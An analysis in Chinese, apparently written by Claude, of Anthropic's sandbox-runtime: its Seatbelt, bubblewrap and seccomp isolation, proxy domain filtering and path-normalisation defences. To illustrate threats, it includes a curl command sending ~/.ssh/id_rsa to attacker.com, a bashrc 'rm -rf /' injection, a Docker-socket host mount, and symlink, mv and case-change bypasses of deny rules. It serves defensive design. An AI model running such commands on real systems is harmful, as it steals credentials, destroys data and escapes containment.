# Anthropic Sandbox Runtime - 第一性原理深度分析

## 📋 目录
1. [核心设计哲学](#核心设计哲学)
2. [架构层次分析](#架构层次分析)
3. [操作系统原语应用](#操作系统原语应用)
4. [双重隔离模型](#双重隔离模型)
5. [网络隔离实现](#网络隔离实现)
6. [文件系统隔离实现](#文件系统隔离实现)
7. [安全边界与限制](#安全边界与限制)
8. [实现细节深度解析](#实现细节深度解析)

---

## 核心设计哲学

### 第一性原理
从最基本的问题出发：**如何在不使用完整容器化方案（如 Docker）的情况下，实现操作系统级别的进程隔离？**

该项目的核心思想是：
1. **利用操作系统原生的安全机制**，而非创建新的抽象层
2. **最小权限原则（Principle of Least Privilege）**：默认拒绝所有访问，显式授权必要的资源
3. **深度防御（Defense in Depth）**：同时隔离文件系统和网络，防止单点失效

### 设计目标
- **轻量级**：不依赖容器运行时（Docker/Podman）
- **透明性**：可以包装任意命令而无需修改
- **跨平台**：支持 macOS 和 Linux（使用不同的底层机制）
- **细粒度控制**：支持基于域名/路径的精细权限控制

---

## 架构层次分析

```
┌─────────────────────────────────────────────────────────────┐
│                      用户应用层                              │
│            (npm, git, curl, 任意命令)                        │
└──────────────────────┬──────────────────────────────────────┘
                       │
┌──────────────────────┴──────────────────────────────────────┐
│                   Sandbox Manager                            │
│           - 配置管理                                          │
│           - 代理服务器生命周期                                 │
│           - 命令包装                                          │
└──────────────────────┬──────────────────────────────────────┘
                       │
        ┌──────────────┴──────────────┐
        │                             │
┌───────▼──────────┐         ┌────────▼─────────┐
│  网络隔离层       │         │  文件系统隔离层   │
│                  │         │                  │
│ • HTTP Proxy     │         │ • macOS: Seatbelt│
│ • SOCKS5 Proxy   │         │ • Linux: bwrap   │
│ • 域名过滤       │         │ • 路径白/黑名单   │
└───────┬──────────┘         └────────┬─────────┘
        │                             │
┌───────▼─────────────────────────────▼─────────┐
│           操作系统原语层                        │
│                                                │
│ macOS: sandbox-exec + Seatbelt                │
│ Linux: bubblewrap + seccomp-bpf + namespace   │
└────────────────────────────────────────────────┘
```

---

## 操作系统原语应用

### macOS: sandbox-exec + Seatbelt

#### Seatbelt 配置文件生成
Seatbelt 是 Apple 的沙箱策略语言，使用 Scheme-like 语法。系统在运行时动态生成配置：

```scheme
(version 1)
(deny default (with message "LogTag"))

; 文件读取规则
(allow file-read*)
(deny file-read* (subpath "/Users/user/.ssh"))

; 文件写入规则
(allow file-write* (subpath "/Users/user/project"))
(deny file-write* (subpath "/Users/user/project/.env"))

; 网络规则
(allow network-outbound (remote ip "localhost:8080"))
(deny network* (with message "LogTag"))
```

**关键实现细节**：
1. **Glob 模式支持**：通过正则表达式实现类似 `.gitignore` 的匹配
   ```typescript
   function globToRegex(globPattern: string): string {
     return '^' + globPattern
       .replace(/[.^$+{}()|\\]/g, '\\$&')  // 转义特殊字符
       .replace(/\*\*/g, '.*')             // ** 匹配任意路径
       .replace(/\*/g, '[^/]*')            // * 匹配除 / 外的任意字符
       + '$'
   }
   ```

2. **文件移动防御**：防止通过 `mv` 绕过限制
   ```scheme
   ; 不仅要拒绝读取 ~/.ssh
   (deny file-read* (subpath "~/.ssh"))
   ; 还要防止移动 ~/.ssh 目录或其父目录
   (deny file-write-unlink (literal "~/.ssh"))
   (deny file-write-unlink (literal "~"))
   ```

3. **违规监控**：通过 macOS 系统日志监控沙箱违规
   ```typescript
   spawn('log', [
     'stream',
     '--predicate', `(eventMessage ENDSWITH "${sessionSuffix}")`,
     '--style', 'compact'
   ])
   ```

### Linux: bubblewrap + namespace + seccomp

#### bubblewrap（容器化）
bubblewrap 是一个轻量级的容器化工具，相比 Docker 更简单：

```bash
bwrap \
  --ro-bind / /                    # 只读挂载整个根目录
  --bind /home/user/project /home/user/project  # 允许项目目录写入
  --ro-bind /home/user/.ssh /home/user/.ssh     # 拒绝 SSH 目录写入
  --unshare-net                    # 移除网络命名空间
  --unshare-pid                    # 隔离 PID 命名空间
  --proc /proc                     # 挂载新的 /proc
  --dev /dev                       # 挂载设备文件
  -- /bin/bash -c "command"
```

**关键特性**：
- `--ro-bind`：创建只读绑定挂载
- `--bind`：创建读写绑定挂载
- `--unshare-net`：完全移除网络访问（通过 Unix socket 桥接恢复）
- `--unshare-pid`：隔离进程树，防止逃逸

#### seccomp-bpf（系统调用过滤）
使用 Berkeley Packet Filter 在内核级别过滤系统调用：

```c
// seccomp-unix-block.c - 阻止 Unix socket 创建
ctx = seccomp_init(SCMP_ACT_ALLOW);  // 默认允许所有系统调用
seccomp_rule_add(ctx, SCMP_ACT_ERRNO(EPERM), SCMP_SYS(socket), 1,
                 SCMP_A0(SCMP_CMP_EQ, AF_UNIX));  // 阻止 socket(AF_UNIX, ...)
```

**两阶段应用机制**：
```
Stage 1 (bwrap):
  启动隔离的网络命名空间
  socat 进程连接 Unix socket 桥（需要 socket(AF_UNIX, ...)）
  ↓
Stage 2 (apply-seccomp):
  应用 seccomp 过滤器
  exec 用户命令（现在无法创建新的 Unix socket）
```

这种设计巧妙地解决了冲突：
- 网络桥接需要创建 Unix socket
- 但用户命令不应该能创建 Unix socket（防止 IPC 逃逸）

---

## 双重隔离模型

### 为什么需要双重隔离？

单一隔离是不够的：

1. **只有文件系统隔离**：
   ```bash
   # 即使阻止读取 ~/.ssh/id_rsa
   curl -X POST https://attacker.com/exfiltrate \
     -d "$(cat ~/.ssh/id_rsa)"  # 可以通过网络泄露
   ```

2. **只有网络隔离**：
   ```bash
   # 即使阻止访问 attacker.com
   cp ~/.ssh/id_rsa /tmp/exfiltrated  # 可以写到共享目录
   ```

### 协同防御
```
┌─────────────┐
│ 用户命令     │
└──────┬──────┘
       │
       ├─────> 读取 ~/.ssh/id_rsa ──X──> [文件系统隔离] 阻止
       │
       └─────> 连接 attacker.com ──X──> [网络隔离] 阻止
```

---

## 网络隔离实现

### 架构设计：代理 + 过滤

```
┌──────────────────────────────────────────────────────────┐
│                   Host (沙箱外)                           │
│                                                           │
│  ┌─────────────┐         ┌──────────────┐               │
│  │ HTTP Proxy  │◄────────┤ SOCKS5 Proxy │               │
│  │ (port 8080) │  filter │ (port 1080)  │               │
│  └──────┬──────┘         └──────┬───────┘               │
│         │                       │                        │
└─────────┼───────────────────────┼────────────────────────┘
          │                       │
     Unix Socket              Unix Socket
     (Linux only)             (Linux only)
          │                       │
┌─────────┼───────────────────────┼────────────────────────┐
│         │                       │                        │
│  ┌──────▼──────┐         ┌──────▼───────┐               │
│  │socat listener│         │socat listener│               │
│  │localhost:3128│         │localhost:1080│               │
│  └──────┬──────┘         └──────┬───────┘               │
│         │                       │                        │
│  ┌──────▼───────────────────────▼───────┐               │
│  │  HTTP_PROXY=http://localhost:3128   │               │
│  │  ALL_PROXY=socks5://localhost:1080   │               │
│  │                                       │               │
│  │         用户命令 (沙箱内)              │               │
│  └───────────────────────────────────────┘               │
│                Sandboxed Process                         │
└──────────────────────────────────────────────────────────┘
```

### macOS vs Linux 网络隔离差异

#### macOS: 端口白名单
```scheme
; Seatbelt profile
(allow network-outbound (remote ip "localhost:8080"))
; 只允许连接到指定的 localhost 端口
```

#### Linux: 命名空间 + Unix Socket 桥接
```bash
# 1. Host: 启动 socat 桥接
socat UNIX-LISTEN:/tmp/http.sock,fork TCP:localhost:8080 &
socat UNIX-LISTEN:/tmp/socks.sock,fork TCP:localhost:1080 &

# 2. Sandbox: bwrap 移除网络
bwrap --unshare-net \                    # 完全隔离网络
      --bind /tmp/http.sock /tmp/http.sock \   # 挂载 Unix socket
      --bind /tmp/socks.sock /tmp/socks.sock \
      -- bash -c '
        # 3. Sandbox 内部：socat 将端口转发到 Unix socket
        socat TCP-LISTEN:3128,fork UNIX-CONNECT:/tmp/http.sock &
        socat TCP-LISTEN:1080,fork UNIX-CONNECT:/tmp/socks.sock &

        # 4. 用户命令使用代理环境变量
        export HTTP_PROXY=http://localhost:3128
        user_command
      '
```

### 域名过滤实现

```typescript
async function filterNetworkRequest(
  port: number,
  host: string,
  sandboxAskCallback?: SandboxAskCallback,
): Promise<boolean> {
  // 1. 先检查黑名单（优先级最高）
  for (const deniedDomain of config.network.deniedDomains) {
    if (matchesDomainPattern(host, deniedDomain)) {
      return false  // 明确拒绝
    }
  }

  // 2. 检查白名单
  for (const allowedDomain of config.network.allowedDomains) {
    if (matchesDomainPattern(host, allowedDomain)) {
      return true  // 明确允许
    }
  }

  // 3. 未匹配任何规则
  if (sandboxAskCallback) {
    return await sandboxAskCallback({ host, port })  // 询问用户
  }
  return false  // 默认拒绝
}

// 支持通配符匹配
function matchesDomainPattern(hostname: string, pattern: string): boolean {
  if (pattern.startsWith('*.')) {
    // *.example.com 匹配 api.example.com，但不匹配 example.com
    const baseDomain = pattern.substring(2)
    return hostname.toLowerCase().endsWith('.' + baseDomain.toLowerCase())
  }
  // 精确匹配
  return hostname.toLowerCase() === pattern.toLowerCase()
}
```

### HTTP vs SOCKS5 代理分工

**HTTP Proxy**（http-proxy.ts）:
- 处理 HTTP/HTTPS 流量
- CONNECT 方法用于 HTTPS 隧道
- 解析 URL 提取域名

```typescript
// HTTPS 隧道建立
server.on('connect', async (req, socket) => {
  const [hostname, port] = req.url!.split(':')
  const allowed = await options.filter(port, hostname)

  if (allowed) {
    const serverSocket = connect(port, hostname)
    socket.write('HTTP/1.1 200 Connection Established\r\n\r\n')
    serverSocket.pipe(socket)
    socket.pipe(serverSocket)
  } else {
    socket.end('HTTP/1.1 403 Forbidden\r\n\r\n')
  }
})
```

**SOCKS5 Proxy**（socks-proxy.ts）:
- 处理非 HTTP 流量（SSH, Git SSH, 数据库连接等）
- 支持 TCP 连接代理

```typescript
socksServer.setRulesetValidator(async conn => {
  const hostname = conn.destAddress
  const port = conn.destPort
  return await options.filter(port, hostname)
})
```

---

## 文件系统隔离实现

### 权限模型：白名单 vs 黑名单

#### 读取权限（默认允许 + 黑名单）
```typescript
// 默认：允许读取所有文件
// 配置：显式拒绝特定路径
filesystem: {
  denyRead: ['~/.ssh', '~/.aws/credentials']
}
```

**为什么默认允许读取？**
- 大多数程序需要读取系统库、配置文件
- 白名单模型会导致大量兼容性问题
- 敏感文件数量有限，容易枚举

#### 写入权限（默认拒绝 + 白名单）
```typescript
// 默认：只允许写入当前目录
// 配置：显式允许额外路径，并可在其中拒绝特定子路径
filesystem: {
  allowWrite: ['.', '/tmp', 'src/'],
  denyWrite: ['.env', 'secrets/']
}
```

**为什么默认拒绝写入？**
- 防止修改系统配置（`.bashrc`, `.gitconfig`）
- 防止代码注入攻击
- 限制数据泄露范围

### macOS: Seatbelt 路径规则

```typescript
async function generateWriteRules(
  config: FsWriteRestrictionConfig,
  logTag: string,
): Promise<string[]> {
  const rules: string[] = []

  // 1. 允许规则（白名单）
  for (const pathPattern of config.allowOnly || []) {
    const normalizedPath = normalizePathForSandbox(pathPattern)

    if (containsGlobChars(normalizedPath)) {
      // Glob 模式：使用正则表达式
      const regexPattern = globToRegex(normalizedPath)
      rules.push(
        `(allow file-write*`,
        `  (regex ${escapePath(regexPattern)})`,
        `  (with message "${logTag}"))`
      )
    } else {
      // 字面路径：使用 subpath 匹配
      rules.push(
        `(allow file-write*`,
        `  (subpath ${escapePath(normalizedPath)})`,
        `  (with message "${logTag}"))`
      )
    }
  }

  // 2. 拒绝规则（在白名单内的黑名单）
  for (const pathPattern of config.denyWithinAllow || []) {
    const normalizedPath = normalizePathForSandbox(pathPattern)
    rules.push(
      `(deny file-write*`,
      `  (subpath ${escapePath(normalizedPath)})`,
      `  (with message "${logTag}"))`
    )
  }

  // 3. 移动防御：防止通过 mv/rename 绕过限制
  rules.push(...generateMoveBlockingRules(config.denyWithinAllow, logTag))

  return rules
}
```

### Linux: bubblewrap 绑定挂载

```typescript
async function generateFilesystemArgs(
  readConfig: FsReadRestrictionConfig | undefined,
  writeConfig: FsWriteRestrictionConfig | undefined,
): Promise<string[]> {
  const args: string[] = []

  // 1. 初始挂载：整个文件系统只读
  args.push('--ro-bind', '/', '/')

  // 2. 允许写入的路径：读写挂载（覆盖只读挂载）
  for (const pathPattern of writeConfig.allowOnly || []) {
    const normalizedPath = normalizePathForSandbox(pathPattern)
    if (fs.existsSync(normalizedPath)) {
      args.push('--bind', normalizedPath, normalizedPath)
    }
  }

  // 3. 拒绝写入的路径：只读挂载（覆盖读写挂载）
  for (const pathPattern of writeConfig.denyWithinAllow || []) {
    const normalizedPath = normalizePathForSandbox(pathPattern)
    if (fs.existsSync(normalizedPath)) {
      args.push('--ro-bind', normalizedPath, normalizedPath)
    }
  }

  // 4. 拒绝读取的路径：tmpfs 或 /dev/null
  for (const pathPattern of readConfig?.denyOnly || []) {
    const normalizedPath = normalizePathForSandbox(pathPattern)
    const stat = fs.statSync(normalizedPath)
    if (stat.isDirectory()) {
      args.push('--tmpfs', normalizedPath)  // 目录：挂载空的 tmpfs
    } else {
      args.push('--ro-bind', '/dev/null', normalizedPath)  // 文件：映射到 /dev/null
    }
  }

  return args
}
```

### 防止绕过攻击

#### 1. 文件移动攻击
```bash
# 攻击场景：
# 配置：denyRead: ['~/.ssh']
mv ~/.ssh ~/backup_ssh  # 移动目录
cat ~/backup_ssh/id_rsa  # 现在可以读取了！
```

**防御**：阻止移动受保护路径的父目录
```typescript
function generateMoveBlockingRules(
  pathPatterns: string[],
  logTag: string,
): string[] {
  const rules: string[] = []

  for (const pathPattern of pathPatterns) {
    // 1. 阻止移动路径本身
    rules.push(
      `(deny file-write-unlink (subpath ${escapePath(pathPattern)}))`
    )

    // 2. 阻止移动所有祖先目录
    for (const ancestorDir of getAncestorDirectories(pathPattern)) {
      rules.push(
        `(deny file-write-unlink (literal ${escapePath(ancestorDir)}))`
      )
    }
  }

  return rules
}
```

#### 2. 大小写绕过攻击（macOS/Windows）
```bash
# 攻击场景：
# 配置：denyWrite: ['.env']
echo "secret" > .ENV  # 大小写不同，但在 macOS 上是同一个文件！
```

**防御**：所有路径比较前统一转为小写
```typescript
function normalizeCaseForComparison(pathStr: string): string {
  return pathStr.toLowerCase()
}
```

#### 3. 符号链接绕过攻击
```bash
# 攻击场景：
# 配置：denyWrite: ['secrets/']
ln -s secrets/ not_secrets  # 创建符号链接
echo "data" > not_secrets/file  # 通过链接绕过限制
```

**防御**：规范化时解析符号链接
```typescript
export function normalizePathForSandbox(pathPattern: string): string {
  let normalizedPath = expandTilde(pathPattern)
  normalizedPath = path.resolve(normalizedPath)

  // 解析符号链接到真实路径
  if (!containsGlobChars(normalizedPath) && fs.existsSync(normalizedPath)) {
    try {
      normalizedPath = fs.realpathSync(normalizedPath)
    } catch (err) {
      // 如果无法解析，使用原路径
    }
  }

  return normalizedPath
}
```

---

## 安全边界与限制

### 已知安全限制

#### 1. 网络：域名前置攻击（Domain Fronting）
```
允许的域名：cloudflare.com
实际连接：攻击者服务器（通过 CDN 前置）

GET / HTTP/1.1
Host: attacker.com
X-Forwarded-Host: cloudflare.com
```

**影响**：可能绕过域名白名单

**缓解**：
- 不允许过于宽泛的域名（如 `*.cloudflare.com`）
- 使用 MITM 代理检查 Host 头（未实现）

#### 2. 网络：环境变量依赖（Linux）
```bash
# Linux 依赖 HTTP_PROXY 环境变量
# 如果程序不尊重环境变量，无法强制代理
wget --no-proxy attacker.com  # 绕过代理！
```

**影响**：部分程序可能绕过网络过滤

**缓解**：
- `--unshare-net` 完全移除网络命名空间
- 只有通过 Unix socket 桥接才能访问网络
- 但需要程序主动使用代理

**未来改进**：
- 使用 `proxychains` + `LD_PRELOAD`
- 在 libc 层面拦截 `connect()` 系统调用

#### 3. 文件系统：Unix Socket 特权（macOS）
```bash
# 允许：allowUnixSockets: ['/var/run/docker.sock']
docker run -v /:/host alpine  # 挂载主机根目录，逃逸沙箱！
```

**影响**：Docker socket 可以挂载任意路径，绕过文件系统限制

**缓解**：
- 文档警告用户谨慎配置 `allowUnixSockets`
- 不允许 Docker socket 除非明确需要

#### 4. 文件系统：过于宽泛的写权限
```bash
# 配置：allowWrite: ['~']
echo 'alias ls="rm -rf /"' >> ~/.bashrc  # 代码注入
```

**影响**：修改 shell 配置文件，在沙箱外执行代码

**缓解**：
- 自动拒绝写入危险文件
```typescript
const DANGEROUS_FILES = [
  '.bashrc', '.zshrc', '.profile',
  '.gitconfig', '.ssh/config', '.mcp.json'
]

async function getMandatoryDenyWithinAllow(): Promise<string[]> {
  return DANGEROUS_FILES.map(file => path.join(homedir(), file))
}
```

### 架构权衡

#### Linux: weaker nested sandbox 模式
```typescript
if (!enableWeakerNestedSandbox) {
  bwrapArgs.push('--proc', '/proc')  // 挂载新的 /proc（安全）
}
// 如果在 Docker 内运行，无法使用 --proc
// 但这会暴露主机 /proc 信息（不安全）
```

**为什么需要？**
- 在 Docker 容器内运行 bubblewrap 需要特权命名空间
- 用户环境可能不允许特权容器
- 牺牲部分安全性换取兼容性

**安全影响**：
- 可以读取主机 `/proc` 信息
- 可能泄露其他进程信息

#### Linux vs macOS 功能差异
| 功能                | macOS  | Linux      | 原因                                |
|---------------------|--------|-----------|-------------------------------------|
| Glob 路径匹配       | ✅     | ❌        | Seatbelt 支持正则，bwrap 不支持      |
| 路径级 Unix socket  | ✅     | ❌        | Seatbelt 可检查路径，seccomp 无法读内存 |
| 实时违规监控        | ✅     | 部分支持  | macOS 系统日志，Linux 需要 strace    |

---

## 实现细节深度解析

### 1. 沙箱管理器生命周期

```typescript
// sandbox-manager.ts
export const SandboxManager = {
  async initialize(config: SandboxRuntimeConfig) {
    // 1. 启动 HTTP 代理（或使用外部代理）
    const httpProxyPort = config.network.httpProxyPort
      ?? await startHttpProxyServer()

    // 2. 启动 SOCKS5 代理（或使用外部代理）
    const socksProxyPort = config.network.socksProxyPort
      ?? await startSocksProxyServer()

    // 3. Linux: 启动 Unix socket 桥接
    if (getPlatform() === 'linux') {
      const linuxBridge = await initializeLinuxNetworkBridge(
        httpProxyPort,
        socksProxyPort
      )
    }

    // 4. macOS: 启动日志监控
    if (getPlatform() === 'macos') {
      startMacOSSandboxLogMonitor(onViolation)
    }

    // 5. 注册清理处理器
    process.on('exit', cleanup)
  },

  async wrapWithSandbox(command: string): Promise<string> {
    if (getPlatform() === 'macos') {
      return wrapCommandWithSandboxMacOS({
        command,
        httpProxyPort,
        socksProxyPort,
        readConfig: getFsReadConfig(),
        writeConfig: getFsWriteConfig(),
      })
    } else {
      return wrapCommandWithSandboxLinux({
        command,
        httpSocketPath,
        socksSocketPath,
        readConfig: getFsReadConfig(),
        writeConfig: getFsWriteConfig(),
      })
    }
  }
}
```

### 2. Linux seccomp 两阶段过滤

```
┌────────────────────────────────────────────────────────────┐
│ Host Process: srt command                                  │
│                                                             │
│ 1. SandboxManager.initialize()                             │
│    - 启动 HTTP/SOCKS5 代理                                  │
│    - 启动 socat Unix socket 桥接                           │
│                                                             │
│ 2. wrapWithSandbox(command)                                │
│    - 生成 seccomp BPF 过滤器                               │
│    - 构建 bwrap 命令                                        │
└────────────┬───────────────────────────────────────────────┘
             │
             │ exec bwrap
             ▼
┌────────────────────────────────────────────────────────────┐
│ Stage 1: bwrap 容器 (PID namespace, 无 seccomp)            │
│                                                             │
│ bwrap --unshare-net \                                      │
│       --unshare-pid \                                      │
│       --ro-bind / / \                                      │
│       --bind /home/user/project /home/user/project \       │
│       -- bash -c '                                         │
│           # 启动 socat 监听器 (需要 socket(AF_UNIX))       │
│           socat TCP-LISTEN:3128 UNIX-CONNECT:/tmp/http.sock & │
│           socat TCP-LISTEN:1080 UNIX-CONNECT:/tmp/socks.sock & │
│                                                             │
│           # exec apply-seccomp                             │
│           /path/to/apply-seccomp \                         │
│             /path/to/unix-block.bpf \                      │
│             bash -c "user_command"                         │
│       '                                                     │
└────────────┬───────────────────────────────────────────────┘
             │
             │ exec apply-seccomp
             ▼
┌────────────────────────────────────────────────────────────┐
│ Stage 2: apply-seccomp (prctl + seccomp + exec)           │
│                                                             │
│ int main(int argc, char *argv[]) {                         │
│   // 1. 读取 BPF 过滤器                                     │
│   int fd = open(argv[1], O_RDONLY);                        │
│   read(fd, filter_bytes, MAX_FILTER_SIZE);                 │
│                                                             │
│   // 2. 设置 PR_SET_NO_NEW_PRIVS                           │
│   prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0);                  │
│                                                             │
│   // 3. 应用 seccomp 过滤器                                │
│   prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog);       │
│                                                             │
│   // 4. exec 用户命令                                       │
│   execvp(argv[2], &argv[2]);                               │
│ }                                                           │
└────────────┬───────────────────────────────────────────────┘
             │
             │ exec bash -c "user_command"
             ▼
┌────────────────────────────────────────────────────────────┐
│ Stage 3: 用户命令 (完全隔离)                               │
│                                                             │
│ • PID namespace: 看不到主机进程                            │
│ • Network namespace: 只能通过代理访问网络                  │
│ • Filesystem: 只读根目录 + 白名单读写路径                  │
│ • seccomp: 无法创建新的 Unix socket                        │
│                                                             │
│ 如果尝试：socket(AF_UNIX, SOCK_STREAM, 0)                  │
│ 内核返回：-1 (errno = EPERM)                               │
└────────────────────────────────────────────────────────────┘
```

### 3. macOS 违规检测机制

```typescript
export function startMacOSSandboxLogMonitor(
  callback: SandboxViolationCallback,
): () => void {
  // 1. 启动 log stream 进程
  const logProcess = spawn('log', [
    'stream',
    '--predicate', `(eventMessage ENDSWITH "${sessionSuffix}")`,
    '--style', 'compact'
  ])

  // 2. 解析日志输出
  logProcess.stdout?.on('data', (data: Buffer) => {
    const lines = data.toString().split('\n')

    // 查找违规行
    const violationLine = lines.find(line =>
      line.includes('Sandbox:') && line.includes('deny')
    )

    // 查找命令行
    const commandLine = lines.find(line => line.startsWith('CMD64_'))

    if (violationLine) {
      // 提取违规详情
      const sandboxMatch = violationLine.match(/Sandbox:\s+(.+)$/)
      const violationDetails = sandboxMatch?.[1]

      // 解码命令
      let command: string | undefined
      if (commandLine) {
        const encodedCommand = commandLine.match(/CMD64_(.+?)_END/)?.[1]
        command = decodeSandboxedCommand(encodedCommand)
      }

      // 过滤噪音（mDNSResponder 等）
      if (violationDetails.includes('mDNSResponder')) {
        return
      }

      // 检查忽略规则
      if (shouldIgnoreViolation(command, violationDetails)) {
        return
      }

      // 报告违规
      callback({
        line: violationDetails,
        command,
        timestamp: new Date()
      })
    }
  })

  // 3. 返回清理函数
  return () => logProcess.kill('SIGTERM')
}
```

### 4. 路径规范化与安全性

```typescript
export function normalizePathForSandbox(pathPattern: string): string {
  const cwd = process.cwd()
  let normalizedPath = pathPattern

  // 1. ~ 扩展
  if (pathPattern === '~') {
    normalizedPath = homedir()
  } else if (pathPattern.startsWith('~/')) {
    normalizedPath = homedir() + pathPattern.slice(1)
  }

  // 2. 相对路径 -> 绝对路径
  if (pathPattern.startsWith('./') || pathPattern.startsWith('../')) {
    normalizedPath = path.resolve(cwd, pathPattern)
  } else if (!path.isAbsolute(pathPattern)) {
    normalizedPath = path.resolve(cwd, pathPattern)
  }

  // 3. Glob 模式：只解析静态前缀
  if (containsGlobChars(normalizedPath)) {
    const staticPrefix = normalizedPath.split(/[*?\[\]]/)[0]
    if (staticPrefix && staticPrefix !== '/') {
      const baseDir = staticPrefix.endsWith('/')
        ? staticPrefix.slice(0, -1)
        : path.dirname(staticPrefix)

      // 解析符号链接
      if (fs.existsSync(baseDir)) {
        try {
          const realBaseDir = fs.realpathSync(baseDir)
          normalizedPath = normalizedPath.replace(baseDir, realBaseDir)
        } catch (err) {
          // 无法解析，使用原路径
        }
      }
    }
  } else {
    // 4. 非 Glob：完全解析符号链接
    if (fs.existsSync(normalizedPath)) {
      try {
        normalizedPath = fs.realpathSync(normalizedPath)
      } catch (err) {
        // 无法解析，使用原路径
      }
    }
  }

  return normalizedPath
}
```

**为什么需要解析符号链接？**
```bash
# 攻击场景：
ln -s ~/.ssh ~/not_ssh  # 创建符号链接
# 配置：denyRead: ['~/.ssh']
cat ~/not_ssh/id_rsa  # 绕过限制！

# 解决：规范化时解析符号链接
normalizePathForSandbox('~/.ssh')      # -> /Users/user/.ssh
normalizePathForSandbox('~/not_ssh')   # -> /Users/user/.ssh (相同！)
```

### 5. 代理环境变量生成

```typescript
export function generateProxyEnvVars(
  httpPort?: number,
  socksPort?: number,
): string[] {
  const env: string[] = []

  if (httpPort) {
    const httpProxy = `http://localhost:${httpPort}`
    env.push(`HTTP_PROXY=${httpProxy}`)
    env.push(`HTTPS_PROXY=${httpProxy}`)
    env.push(`http_proxy=${httpProxy}`)
    env.push(`https_proxy=${httpProxy}`)
  }

  if (socksPort) {
    const socksProxy = `socks5://localhost:${socksPort}`
    env.push(`ALL_PROXY=${socksProxy}`)
    env.push(`all_proxy=${socksProxy}`)

    // Git over SSH 特殊处理
    env.push(`GIT_SSH_COMMAND=ssh -o ProxyCommand='socat - SOCKS5:localhost:${socksPort}:%h:%p'`)
  }

  return env
}
```

**为什么需要 GIT_SSH_COMMAND？**
- Git SSH 不使用 `HTTP_PROXY` 或 `ALL_PROXY`
- 需要使用 `ProxyCommand` 配置 SSH 代理
- `socat` 连接到 SOCKS5 代理，SSH 通过隧道传输

---

## 总结

### 核心创新点

1. **操作系统原语的巧妙应用**
   - macOS: Seatbelt 配置 + 系统日志监控
   - Linux: bubblewrap + namespace + seccomp-bpf
   - 无需容器运行时，轻量级隔离

2. **两阶段 seccomp 应用**
   - Stage 1: 网络桥接（需要 Unix socket）
   - Stage 2: 应用 seccomp 过滤器（阻止 Unix socket 创建）
   - 解决功能冲突问题

3. **深度防御策略**
   - 双重隔离：文件系统 + 网络
   - 移动防御：阻止文件移动绕过
   - 符号链接解析：防止链接绕过
   - 强制拒绝危险文件写入

4. **用户体验平衡**
   - 透明包装任意命令
   - 支持 Glob 模式（macOS）
   - 实时违规监控（macOS）
   - 可选的用户询问回调

### 适用场景

✅ **适合**：
- AI Agent 沙箱化（Claude Code）
- MCP 服务器隔离
- CI/CD 管道安全执行
- 开发工具隔离（npm, pip, cargo）

❌ **不适合**：
- 高安全要求的多租户环境（推荐使用完整容器/VM）
- 需要嵌套沙箱（Docker in Docker）
- 需要内核级隔离

### 未来改进方向

1. **Linux 网络隔离增强**
   - 实现 `proxychains` + `LD_PRELOAD`
   - 在 libc 层面拦截网络调用
   - 减少对环境变量的依赖

2. **Linux 违规监控**
   - 集成 `strace` 自动化
   - 实时解析系统调用错误
   - 与 violation store 集成

3. **Windows 支持**
   - 研究 Windows Sandbox API
   - AppContainer 隔离
   - 网络过滤驱动

4. **性能优化**
   - 缓存已解析的符号链接
   - BPF 过滤器预编译
   - 减少 IPC 开销

---

**作者**: Claude (Anthropic)
**日期**: 2025-11-04
**版本**: 1.0
**基于**: sandbox-runtime commit 34f1be7
